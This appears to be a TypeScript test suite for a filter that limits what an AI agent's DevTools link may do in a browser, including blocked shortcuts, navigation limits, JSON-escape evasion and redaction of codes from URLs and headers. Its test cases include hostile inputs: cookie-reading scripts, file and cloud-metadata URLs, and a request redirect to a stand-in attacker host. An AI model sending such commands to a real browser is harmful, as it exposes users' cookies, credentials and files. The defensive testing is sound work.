test('handoff block "all": only page-state events pass to the agent, and a screencast frame is read for its ack', () => {
  const ev = (method: string, params: object = {}) => JSON.stringify({ method, params, sessionId: 'S' });
  for (const m of ['Page.screencastFrame', 'Runtime.consoleAPICalled', 'Runtime.bindingCalled', 'Runtime.exceptionThrown', 'Log.entryAdded',
    'Page.javascriptDialogOpening', 'DOM.setChildNodes', 'Accessibility.nodesUpdated', 'DOMStorage.domStorageItemUpdated', 'Tracing.dataCollected',
    'HeapProfiler.addHeapSnapshotChunk', 'Target.receivedMessageFromTarget', 'Page.downloadWillBegin']) {
    expect(gateEvent(ev(m), 'all')).toBeNull();
  }
  for (const m of ['Page.frameNavigated', 'Page.lifecycleEvent', 'Runtime.executionContextCreated', 'Target.attachedToTarget', 'Target.targetInfoChanged',
    'Page.screencastVisibilityChanged', 'Inspector.detached']) {
    expect(gateEvent(ev(m), 'all')).toBe(ev(m));
  }
  // What they keep loses query, fragment and title: a code riding in a URL or a tab's title stays out.
  expect(JSON.parse(gateEvent(ev('Page.navigatedWithinDocument', { frameId: 'F', url: 'https://a.example/cb?code=482913#t=1' }), 'all')!).params.url)
    .toBe('https://a.example/cb');
  const info = JSON.parse(gateEvent(ev('Target.targetInfoChanged', { targetInfo: { targetId: 'T', type: 'page', title: 'Code 482913', url: 'https://a.example/?c=482913' } }), 'all')!);
  expect(info.params.targetInfo).toEqual({ targetId: 'T', type: 'page', title: '', url: 'https://a.example/' });
  expect(gateEvent(ev('Page.frameNavigated', { frame: { id: 'F', url: 'https://a.example/x?y=482913', urlFragment: '#482913' } }), 'all')).not.toContain('482913');
  // A message that does not parse goes under "all", passes under "input".
  expect(gateEvent('{"method":"Runtime.consoleAPICalled","params":{"x":"\\v"', 'all')).toBeNull();
  // Network, Fetch and Audits still pass blanked; an answer to the agent's own command passes.
  expect(gateEvent(ev('Network.requestWillBeSent', { request: { postData: 'pw=1', headers: { a: 'b' } } }), 'all')).not.toContain('pw=1');
  expect(gateEvent('{"id":7,"result":{}}', 'all')).toBe('{"id":7,"result":{}}');
  // Under block "input" the agent keeps its eyes: a frame and a console message pass as sent.
  for (const m of ['Page.screencastFrame', 'Runtime.consoleAPICalled']) expect(gateEvent(ev(m), 'input')).toBe(ev(m));
  expect(screencastFrame(parseMessage(JSON.stringify({ method: 'Page.screencastFrame', sessionId: 'S', params: { data: 'AA', sessionId: 9 } })))).toEqual({ frame: 9, sessionId: 'S' });
  expect(screencastFrame(parseMessage(ev('Page.frameNavigated')))).toBeNull();
  // Escaped, the same frame is the same frame.
  expect(screencastFrame(parseMessage('{"m\\u0065thod":"Page.screencast\\u0046rame","sessionId":"S","params":{"data":"AA","sessionId":9}}'))).toEqual({ frame: 9, sessionId: 'S' });
});

/** The same JSON with every `"word"` spelled with its first letter (or a dot) as a \u escape. */
const esc = (json: string, word: string, at = 0) => json.split(`"${word}"`).join(
  `"${word.slice(0, at)}\\u${word.charCodeAt(at).toString(16).padStart(4, '0')}${word.slice(at + 1)}"`);
/** Every escaped spelling of a message this test knows: each key and string value, first letter and dot. */
function spellings(m: object): string[] {
  const text = JSON.stringify(m);
  const words = new Set<string>();
  const walk = (v: unknown) => {
    if (typeof v === 'string') words.add(v);
    else if (v && typeof v === 'object') for (const [k, x] of Object.entries(v)) { words.add(k); walk(x); }
  };
  walk(m);
  const out: string[] = [];
  for (const w of words) {
    if (!w) continue;
    out.push(esc(text, w));
    const dot = w.indexOf('.');
    if (dot > 0) out.push(esc(text, w, dot));
  }
  return out;
}

test('a JSON escape never changes a decision: every escaped spelling of each message a scope or the gate treats specially is judged as the plain one', () => {
  const ntp: Sessions = new Map([['N', { type: 'page', url: 'chrome://newtab/' }]]);
  const scoped: ['view' | 'control', object, Sessions?][] = [
    ['view', { id: 1, method: 'Target.setDiscoverTargets', params: { discover: false } }],
    ['control', { id: 1, method: 'Target.setDiscoverTargets', params: { discover: false }, sessionId: 'S' }],
    ['view', { id: 2, method: 'Runtime.evaluate', params: { expression: 'performance.timeOrigin', returnByValue: true }, sessionId: 'S' }],
    ['view', { id: 3, method: 'Runtime.evaluate', params: { expression: 'document.cookie', returnByValue: true }, sessionId: 'S' }],
    ['view', { id: 4, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'S' }],
    ['control', { id: 5, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'S' }],
    ['control', { id: 6, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'N' }, ntp],
    ['control', { id: 7, method: 'Page.reload', params: {}, sessionId: 'S' }],
    ['control', { id: 8, method: 'Page.reload', params: { scriptToEvaluateOnLoad: 'document.cookie' }, sessionId: 'S' }],
    ['control', { id: 9, method: 'Input.dispatchMouseEvent', params: { type: 'mouseReleased', x: 1, y: 1, button: 'back' }, sessionId: 'S' }],
    ['control', { id: 10, method: 'Input.dispatchMouseEvent', params: { type: 'mouseReleased', x: 1, y: 1, button: 'left' }, sessionId: 'S' }],
    ['control', { id: 11, method: 'Page.navigateToHistoryEntry', params: { entryId: 1 }, sessionId: 'S' }],
    ['control', { id: 12, method: 'Target.attachToTarget', params: { targetId: 'T', flatten: false } }],
    ['control', { id: 13, method: 'Target.attachToTarget', params: { targetId: 'T', flatten: true } }],
    ['control', { id: 14, method: 'Input.dispatchDragEvent', params: { type: 'drop', x: 1, y: 1, data: { items: [{ mimeType: 'text/uri-list', data: 'file:///etc/passwd' }], dragOperationsMask: 1 } }, sessionId: 'S' }],
    ['view', { id: 15, method: 'Platinum.getLiveInfo' }],
    ['control', { id: 16, method: 'Storage.getCookies', params: {} }],
  ];
  let n = 0;
  for (const [mode, m, sessions] of scoped) {
    const plain = filter.command(JSON.stringify(m), sessions ?? web, undefined, POLICIES[mode]);
    for (const t of spellings(m)) { expect(filter.command(t, sessions ?? web, undefined, POLICIES[mode])).toEqual(plain); n++; }
  }
  const gated: ['input' | 'all', object][] = [
    ['input', { id: 1, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'S' }],
    ['input', { id: 2, method: 'Target.sendMessageToTarget', params: { sessionId: 'N', message: '{}' } }],
    ['input', { id: 3, method: 'Runtime.evaluate', params: { expression: '1' }, sessionId: 'S' }],
    ['all', { id: 4, method: 'Runtime.evaluate', params: { expression: '1' }, sessionId: 'S' }],
    ['all', { id: 5, method: 'Fetch.continueRequest', params: { requestId: 'r', url: 'https://evil.example/', postData: 'eA==' }, sessionId: 'S' }],
    ['all', { id: 6, method: 'Fetch.continueWithAuth', params: { requestId: 'r', authChallengeResponse: { response: 'ProvideCredentials', username: 'u', password: 'p' } } }],
    ['all', { id: 7, method: 'Runtime.runIfWaitingForDebugger', sessionId: 'S' }],
  ];
  for (const [block, m] of gated) {
    const plain = gateCommand(JSON.stringify(m), { id: 'hnd_E', block });
    for (const t of spellings(m)) { expect(gateCommand(t, { id: 'hnd_E', block })).toEqual(plain); n++; }
  }
  // And what the agent receives: escaped methods and keys are judged as the plain event.
  const events: object[] = [
    { method: 'Network.requestWillBeSent', params: { requestId: '1', request: { url: 'https://a.example/?c=1', method: 'POST', headers: { Cookie: 'x' }, postData: 'pw=1' } } },
    { method: 'Runtime.consoleAPICalled', params: { type: 'log', args: [{ type: 'string', value: 'typed' }] } },
    { method: 'Target.receivedMessageFromTarget', params: { sessionId: 'N', message: '{}' } },
    { method: 'Page.navigatedWithinDocument', params: { frameId: 'F', url: 'https://a.example/?code=1' } },
  ];
  for (const block of ['input', 'all'] as const) {
    for (const e of events) {
      const plain = gateEvent(JSON.stringify(e), block);
      for (const t of spellings(e)) {
        const got = gateEvent(t, block);
        // A message that passes untouched passes as it came (its own spelling); otherwise the same result.
        if (plain === JSON.stringify(e)) expect(got).toBe(t); else expect(got).toEqual(plain);
        n++;
      }
    }
  }
  expect(n).toBeGreaterThan(200);
});


test('handoff block "all": headers that carry URLs lose query and fragment in Fetch events (Referer, Location, Origin, Link)', () => {
  const paused = (h: object, rh?: object[]) => JSON.stringify({ method: 'Fetch.requestPaused', sessionId: 'S', params: {
    requestId: 'i-1', request: { url: 'https://a.example/done?x=1', method: 'POST', headers: h }, ...(rh ? { responseStatusCode: 302, responseHeaders: rh } : {}) } });
  const req = JSON.parse(gateEvent(paused({ Referer: 'https://a.example/login?otp=123456#f', Origin: 'https://a.example', 'Content-Type': 'text/plain',
    Link: '<https://cdn.example/x.css?sig=abc123>; rel=preload' }), 'all')!).params.request;
  expect(req).toEqual({ url: 'https://a.example/done', method: 'POST',
    headers: { Referer: 'https://a.example/login', Origin: 'https://a.example', 'Content-Type': 'text/plain', Link: '<https://cdn.example/x.css>; rel=preload' } });
  const res = JSON.parse(gateEvent(paused({}, [{ name: 'Location', value: '/landing?code=OAUTHCODE' }, { name: 'location', value: 'https://a.example/cb?code=OAUTHCODE#s' },
    { name: 'Refresh', value: '0; url=https://a.example/next?code=OAUTHCODE' }, { name: 'Content-Type', value: 'text/html' }]), 'all')!).params.responseHeaders;
  expect(res).toEqual([{ name: 'Location', value: '/landing' }, { name: 'location', value: 'https://a.example/cb' },
    { name: 'Refresh', value: '0; url=https://a.example/next' }, { name: 'Content-Type', value: 'text/html' }]);
  // Under block "input" the agent keeps its eyes: the headers pass but for credentials.
  expect(gateEvent(paused({ Referer: 'https://a.example/login?otp=123456' }), 'input')).toContain('otp=123456');
});

test('drive: a browser window\'s buttons, on the public web only; still no script, cookies, network, storage or files', () => {
  const ok = (m: object, st?: FilterState) => { const v = send('drive', m, web, st); expect(v.reply).toBeUndefined(); expect(v.forward).toBeDefined(); };
  const no = (m: object, st?: FilterState) => expect(refused(send('drive', m, web, st))).toBe(true);
  // What a control link may send, a drive link may.
  for (const m of [...VIEWER, ...INPUT]) ok({ id: 1, ...m });
  // Go to an address, open a tab (blank or on an address), stop a load.
  ok({ id: 2, method: 'Page.navigate', params: { url: 'https://b.example/path?q=1' }, sessionId: 'S' });
  ok({ id: 3, method: 'Target.createTarget', params: { url: 'about:blank' } });
  ok({ id: 4, method: 'Target.createTarget', params: { url: 'https://duckduckgo.com/?q=platinum' } });
  ok({ id: 5, method: 'Target.createTarget', params: {} });
  ok({ id: 6, method: 'Page.stopLoading', params: {}, sessionId: 'S' });
  // Never to Chromium's own pages, a file, script, the DevTools port, the guest or a private network.
  for (const url of ['chrome://settings/passwords', 'chrome://newtab/', 'file:///etc/passwd', 'javascript:alert(document.cookie)', 'devtools://devtools/bundled/inspector.html',
    'view-source:https://a.example/', 'http://localhost:9222/json/new?file:///etc/passwd', 'http://127.0.0.1:3000/', 'http://[::1]/', 'http://10.0.0.5/', 'http://169.254.169.254/latest/meta-data/',
    'https://a.example:9222/', 'http://0x7f000001/', 42]) {
    no({ id: 7, method: 'Page.navigate', params: { url }, sessionId: 'S' });
    no({ id: 8, method: 'Target.createTarget', params: { url } });
  }
  // Not into another browser context.
  no({ id: 9, method: 'Target.createTarget', params: { url: 'about:blank', browserContextId: 'CTX' } });
  // Still no history buttons on the mouse, no scripted reload, and none of what neither scope may send.
  for (const m of HISTORY.slice(1)) no({ id: 10, ...m });
  no({ id: 11, method: 'Page.reload', params: { scriptToEvaluateOnLoad: '1' }, sessionId: 'S' });
  // (Going to a public address and opening a tab on one are what a drive link adds; closing an unknown target is not.)
  for (const m of NEVER.filter((x) => x.method !== 'Page.navigate' && x.method !== 'Target.createTarget')) no({ id: 12, ...m });
  // A session on Chromium's own page takes nothing, an address included.
  const ntp: Sessions = new Map([['N', { type: 'page', url: 'chrome://newtab/' }]]);
  expect(refused(send('drive', { id: 13, method: 'Page.navigate', params: { url: 'https://a.example/' }, sessionId: 'N' }, ntp))).toBe(true);
  expect(JSON.parse(send('drive', { id: 14, method: 'Runtime.callFunctionOn', params: {}, sessionId: 'S' }).reply!).error.message)
    .toContain('a drive live link watches, sends input and opens or moves web pages, nothing else');
});

test('drive: a history step only to an entry this connection was shown, on the web; only page tabs close', () => {
  const st = filter.newState(web);
  const step = (entryId: number) => send('drive', { id: 20, method: 'Page.navigateToHistoryEntry', params: { entryId }, sessionId: 'S' }, web, st);
  // Not shown yet: refused.
  expect(refused(step(3))).toBe(true);
  // The tab's history, asked and answered on this connection (the relay reads the answer: liveRelay.ts).
  expect(send('drive', { id: 21, method: 'Page.getNavigationHistory', params: {}, sessionId: 'S' }, web, st).forward).toBeDefined();
  filter.historyAnswer(JSON.stringify({ id: 21, sessionId: 'S', result: { currentIndex: 1, entries: [
    { id: 1, url: 'chrome://newtab/' }, { id: 2, url: 'https://a.example/' }, { id: 3, url: 'https://b.example/' }] } }), st);
  expect(step(3).forward).toBeDefined();
  expect(step(2).forward).toBeDefined();
  // Back onto the new tab page, or to an entry it was never shown: refused.
  expect(refused(step(1))).toBe(true);
  expect(refused(step(99))).toBe(true);
  // An answer to a history read nobody asked for shows nothing.
  filter.historyAnswer(JSON.stringify({ id: 999, sessionId: 'S', result: { currentIndex: 0, entries: [{ id: 50, url: 'https://c.example/' }] } }), st);
  expect(refused(step(50))).toBe(true);
  // Close: a page tab this connection's discovery has seen, on the web or blank; nothing else.
  st.targets.set('P', { type: 'page', url: 'https://a.example/' });
  st.targets.set('B', { type: 'page', url: 'about:blank' });
  st.targets.set('N', { type: 'page', url: 'chrome://newtab/' });
  st.targets.set('W', { type: 'service_worker', url: 'https://a.example/sw.js' });
  st.targets.set('X', { type: 'browser', url: '' });
  const close = (targetId: string) => send('drive', { id: 22, method: 'Target.closeTarget', params: { targetId } }, web, st);
  expect(close('P').forward).toBeDefined();
  expect(close('B').forward).toBeDefined();
  for (const t of ['N', 'W', 'X', 'unknown']) expect(refused(close(t))).toBe(true);
  // A control link still takes none of it.
  for (const m of [{ method: 'Page.navigate', params: { url: 'https://a.example/' }, sessionId: 'S' }, { method: 'Target.createTarget', params: {} },
    { method: 'Target.closeTarget', params: { targetId: 'P' } }, { method: 'Page.stopLoading', params: {}, sessionId: 'S' }]) {
    expect(refused(send('control', { id: 23, ...m }, web, st))).toBe(true);
  }
});

test('a drive token is read as drive; a mode that is not one is no token', () => {
  const c: LiveClaims = { s: 'sbx_A', b: 'brw_A', o: 'org_a', m: 'drive', k: 'lvl_A', g: 1, x: Math.floor(Date.now() / 1000) + 60 };
  expect(readLiveToken(mintLiveToken(c))?.m).toBe('drive');
  expect(readLiveToken(mintLiveToken({ ...c, m: 'owner' as never }))).toBeNull();
});

test('drive: a tab on a loopback or private address or the DevTools port is not shown or driven; view and control keep watching localhost', () => {
  const port = filter.DEVTOOLS_PORT;
  for (const url of ['http://127.0.0.1:3000/', 'http://localhost:8080/', 'http://10.1.2.3/', 'http://[::1]/', `http://127.0.0.1:${port}/json/version`, `https://a.example:${port}/`, 'chrome://newtab/']) {
    expect(driveTarget({ type: 'page', url })).toBe(false);
  }
  for (const url of ['https://a.example/', 'about:blank', '', 'data:text/html,hi', 'about:srcdoc']) expect(driveTarget({ type: 'page', url })).toBe(true);
  expect(driveTarget({ type: 'browser' })).toBe(true);
  // A session on a local app: view and control watch it and act there (an agent may work on one); drive does not.
  const local: Sessions = new Map([['L', { targetId: 'L', type: 'page', url: 'http://127.0.0.1:3000/' }]]);
  expect(send('control', { id: 1, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'L' }, local).forward).toBeDefined();
  expect(refused(send('drive', { id: 1, method: 'Input.insertText', params: { text: 'x' }, sessionId: 'L' }, local))).toBe(true);
  expect(refused(send('drive', { id: 2, method: 'Page.startScreencast', params: {}, sessionId: 'L' }, local))).toBe(true);
  // Which sessions a link still shows, as its target is now (a public page that redirected to loopback).
  const st = filter.newState(new Map([['S', { targetId: 'T', type: 'page', url: 'https://a.example/' }]]));
  const sessions = st.sessions as Sessions;
  expect(sessionShows(POLICIES.drive, sessions, st, 'S')).toBe(true);
  st.targets.set('T', { type: 'page', url: `http://127.0.0.1:${port}/json/version` });
  expect(sessionShows(POLICIES.drive, sessions, st, 'S')).toBe(false);
  expect(sessionShows(POLICIES.control, sessions, st, 'S')).toBe(false);   // the DevTools port: no link shows it
  st.targets.set('T', { type: 'page', url: 'http://127.0.0.1:3000/' });
  expect(sessionShows(POLICIES.drive, sessions, st, 'S')).toBe(false);
  expect(sessionShows(POLICIES.control, sessions, st, 'S')).toBe(true);
  expect(sessionShows(POLICIES.drive, sessions, st, 'unknown')).toBe(false);
  // Closing: not a tab on a local address.
  st.targets.set('LOC', { type: 'page', url: 'http://127.0.0.1:3000/' });
  expect(refused(send('drive', { id: 3, method: 'Target.closeTarget', params: { targetId: 'LOC' } }, web, st))).toBe(true);
});

test('drive: a new tab takes only url, newWindow and background', () => {
  const ok = (params: object) => expect(send('drive', { id: 1, method: 'Target.createTarget', params }).forward).toBeDefined();
  const no = (params: object) => expect(refused(send('drive', { id: 1, method: 'Target.createTarget', params }))).toBe(true);
  ok({ url: 'https://a.example/' }); ok({ url: 'about:blank', newWindow: true }); ok({ url: 'about:blank', background: true });
  for (const extra of [{ hidden: true }, { forTab: true }, { enableBeginFrameControl: true }, { browserContextId: 'C' }, { width: 1, height: 1 }]) no({ url: 'about:blank', ...extra });
});

// ── a control link's keys reach the page, never the browser's shortcuts ─────

const keyEv = (key: string, code: string, vk: number, modifiers = 0, type = 'rawKeyDown') =>
  ({ method: 'Input.dispatchKeyEvent', params: { type, key, code, windowsVirtualKeyCode: vk, nativeVirtualKeyCode: vk, modifiers }, sessionId: 'S' });
const CTRL = 2, ALT = 1, META = 4, SHIFT = 8;

test('control keys: Ctrl+T, Ctrl+W, Ctrl+N, Ctrl+L, Ctrl+=, Ctrl+Shift+Q, F-keys, Alt and Meta are refused', () => {
  const shortcuts = [
    keyEv('t', 'KeyT', 84, CTRL), keyEv('w', 'KeyW', 87, CTRL), keyEv('n', 'KeyN', 78, CTRL), keyEv('l', 'KeyL', 76, CTRL),
    keyEv('=', 'Equal', 187, CTRL), keyEv('-', 'Minus', 189, CTRL), keyEv('0', 'Digit0', 48, CTRL), keyEv('Q', 'KeyQ', 81, CTRL | SHIFT),
    keyEv('Tab', 'Tab', 9, CTRL), keyEv('PageDown', 'PageDown', 34, CTRL), keyEv('Delete', 'Delete', 46, CTRL | SHIFT),
    keyEv('C', 'KeyC', 67, CTRL | SHIFT), keyEv('I', 'KeyI', 73, CTRL | SHIFT),
    keyEv('F5', 'F5', 116), keyEv('F6', 'F6', 117), keyEv('F11', 'F11', 122), keyEv('F12', 'F12', 123),
    keyEv('d', 'KeyD', 68, ALT), keyEv('ArrowLeft', 'ArrowLeft', 37, ALT), keyEv('F4', 'F4', 115, ALT), keyEv('t', 'KeyT', 84, META),
    keyEv('BrowserBack', 'BrowserBack', 166), keyEv('BrowserRefresh', 'BrowserRefresh', 168), keyEv('ContextMenu', 'ContextMenu', 93),
    keyEv('Alt', 'AltLeft', 18), keyEv('Meta', 'MetaLeft', 91),
    // Every name is judged: a T by its code or key under an allowed virtual key code is still a T.
    keyEv('t', 'KeyA', 65, CTRL), keyEv('a', 'KeyT', 65, CTRL), keyEv('a', 'KeyA', 84, CTRL),
    { method: 'Input.dispatchKeyEvent', params: { type: 'rawKeyDown', key: 't', modifiers: CTRL }, sessionId: 'S' },
    { method: 'Input.dispatchKeyEvent', params: { type: 'rawKeyDown', code: 'KeyT', modifiers: CTRL }, sessionId: 'S' },
    { method: 'Input.dispatchKeyEvent', params: { type: 'rawKeyDown', windowsVirtualKeyCode: 84, modifiers: CTRL }, sessionId: 'S' },
    // No name at all with Ctrl held, or a name this does not know: refused, not guessed.
    { method: 'Input.dispatchKeyEvent', params: { type: 'rawKeyDown', modifiers: CTRL }, sessionId: 'S' },
    keyEv('Unidentified', 'IntlBackslash', 226, CTRL), keyEv('t', 'KeyT', 84, -1), keyEv('t', 'KeyT', 84, 2.5),
  ];
  for (const m of shortcuts) expect([m.params, refused(send('control', { id: 1, ...m }))]).toEqual([m.params, true]);
  // The wheel with Ctrl held zooms: refused; without it, it scrolls.
  expect(refused(send('control', { id: 2, method: 'Input.dispatchMouseEvent', params: { type: 'mouseWheel', x: 5, y: 5, deltaX: 0, deltaY: -100, modifiers: CTRL }, sessionId: 'S' }))).toBe(true);
  expect(send('control', { id: 3, method: 'Input.dispatchMouseEvent', params: { type: 'mouseWheel', x: 5, y: 5, deltaX: 0, deltaY: 100 }, sessionId: 'S' }).forward).toBeDefined();
});

test('control keys: typing, Enter, Tab, Escape, the arrows, and Ctrl with A C V X Y Z F and the editing keys go on', () => {
  const editing = [
    keyEv('a', 'KeyA', 65), { ...keyEv('a', 'KeyA', 65, 0, 'keyDown'), params: { ...keyEv('a', 'KeyA', 65).params, type: 'keyDown', text: 'a' } },
    keyEv('A', 'KeyA', 65, SHIFT), keyEv('Enter', 'Enter', 13), keyEv('Tab', 'Tab', 9), keyEv('Tab', 'Tab', 9, SHIFT), keyEv('Escape', 'Escape', 27),
    keyEv('ArrowLeft', 'ArrowLeft', 37), keyEv('PageDown', 'PageDown', 34), keyEv('Backspace', 'Backspace', 8), keyEv('@', 'Digit2', 50, SHIFT),
    ...['a', 'c', 'v', 'x', 'y', 'z', 'f'].map((c) => keyEv(c, `Key${c.toUpperCase()}`, c.toUpperCase().charCodeAt(0), CTRL)),
    keyEv('Control', 'ControlLeft', 17, CTRL), keyEv('Shift', 'ShiftLeft', 16, CTRL | SHIFT),
    keyEv('Backspace', 'Backspace', 8, CTRL), keyEv('Delete', 'Delete', 46, CTRL), keyEv('ArrowRight', 'ArrowRight', 39, CTRL | SHIFT),
    keyEv('Home', 'Home', 36, CTRL), keyEv('End', 'End', 35, CTRL | SHIFT),
    keyEv('Z', 'KeyZ', 90, CTRL | SHIFT), keyEv('V', 'KeyV', 86, CTRL | SHIFT),
    { ...keyEv('a', 'KeyA', 65, CTRL), params: { ...keyEv('a', 'KeyA', 65, CTRL).params, commands: ['selectAll'] } },
    { ...keyEv('a', 'KeyA', 65, CTRL, 'keyUp') },
  ];
  for (const m of editing) expect([m.params, send('control', { id: 1, ...m }).forward !== undefined]).toEqual([m.params, true]);
});

test('control keys without Ctrl: only keys a person types with; New (235), Close (236), Shift+Escape and the rest are refused', () => {
  const raw = (vk: number, modifiers = 0) => ({ method: 'Input.dispatchKeyEvent', params: { type: 'rawKeyDown', windowsVirtualKeyCode: vk, modifiers }, sessionId: 'S' });
  // The review's scan on Chromium 131: 235 opened a tab, 236 closed one (the last: Chromium quit),
  // Shift+Escape opened the Task Manager. Any key off the list is refused, so the next one too.
  const refusedKeys = [raw(235), raw(236), raw(235, SHIFT), raw(236, SHIFT), keyEv('Escape', 'Escape', 27, SHIFT), raw(27, SHIFT),
    raw(1), raw(3), raw(19), raw(41), raw(42), raw(43), raw(44), raw(47), raw(91), raw(93), raw(95), raw(116), raw(145), raw(166),
    raw(173), raw(179), raw(183), raw(224), raw(225), raw(227), raw(230), raw(246), raw(250), raw(254), raw(255),
    keyEv('New', 'Unidentified', 235), keyEv('Unidentified', '', 0), keyEv('F5', 'F5', 0), keyEv('x', 'Lang1', 0)];
  for (const m of refusedKeys) expect([m.params, refused(send('control', { id: 1, ...m }))]).toEqual([m.params, true]);
  // What a person types: letters, digits, punctuation, Space, Enter, Tab, Escape, editing, the numpad, locks, an accent, an IME.
  const typing = [keyEv('a', 'KeyA', 65), keyEv('Z', 'KeyZ', 90, SHIFT), keyEv('7', 'Digit7', 55), keyEv('@', 'Digit2', 50, SHIFT),
    keyEv(';', 'Semicolon', 186), keyEv('/', 'Slash', 191), keyEv('[', 'BracketLeft', 219), keyEv('\'', 'Quote', 222),
    keyEv('<', 'IntlBackslash', 226, SHIFT), keyEv(' ', 'Space', 32), keyEv('Enter', 'NumpadEnter', 13), keyEv('Escape', 'Escape', 27),
    keyEv('Insert', 'Insert', 45, SHIFT), keyEv('Delete', 'Delete', 46, SHIFT), keyEv('PageUp', 'PageUp', 33), keyEv('5', 'Numpad5', 101),
    keyEv('+', 'NumpadAdd', 107), keyEv('Clear', 'Numpad5', 12), keyEv('CapsLock', 'CapsLock', 20), keyEv('NumLock', 'NumLock', 144),
    keyEv('Dead', 'Quote', 222), keyEv('Process', 'KeyA', 229), keyEv('é', 'KeyE', 69), keyEv('ü', 'BracketLeft', 186),
    { method: 'Input.dispatchKeyEvent', params: { type: 'char', text: 'ß' }, sessionId: 'S' }];
  for (const m of typing) expect([m.params, send('control', { id: 2, ...m }).forward !== undefined]).toEqual([m.params, true]);
});
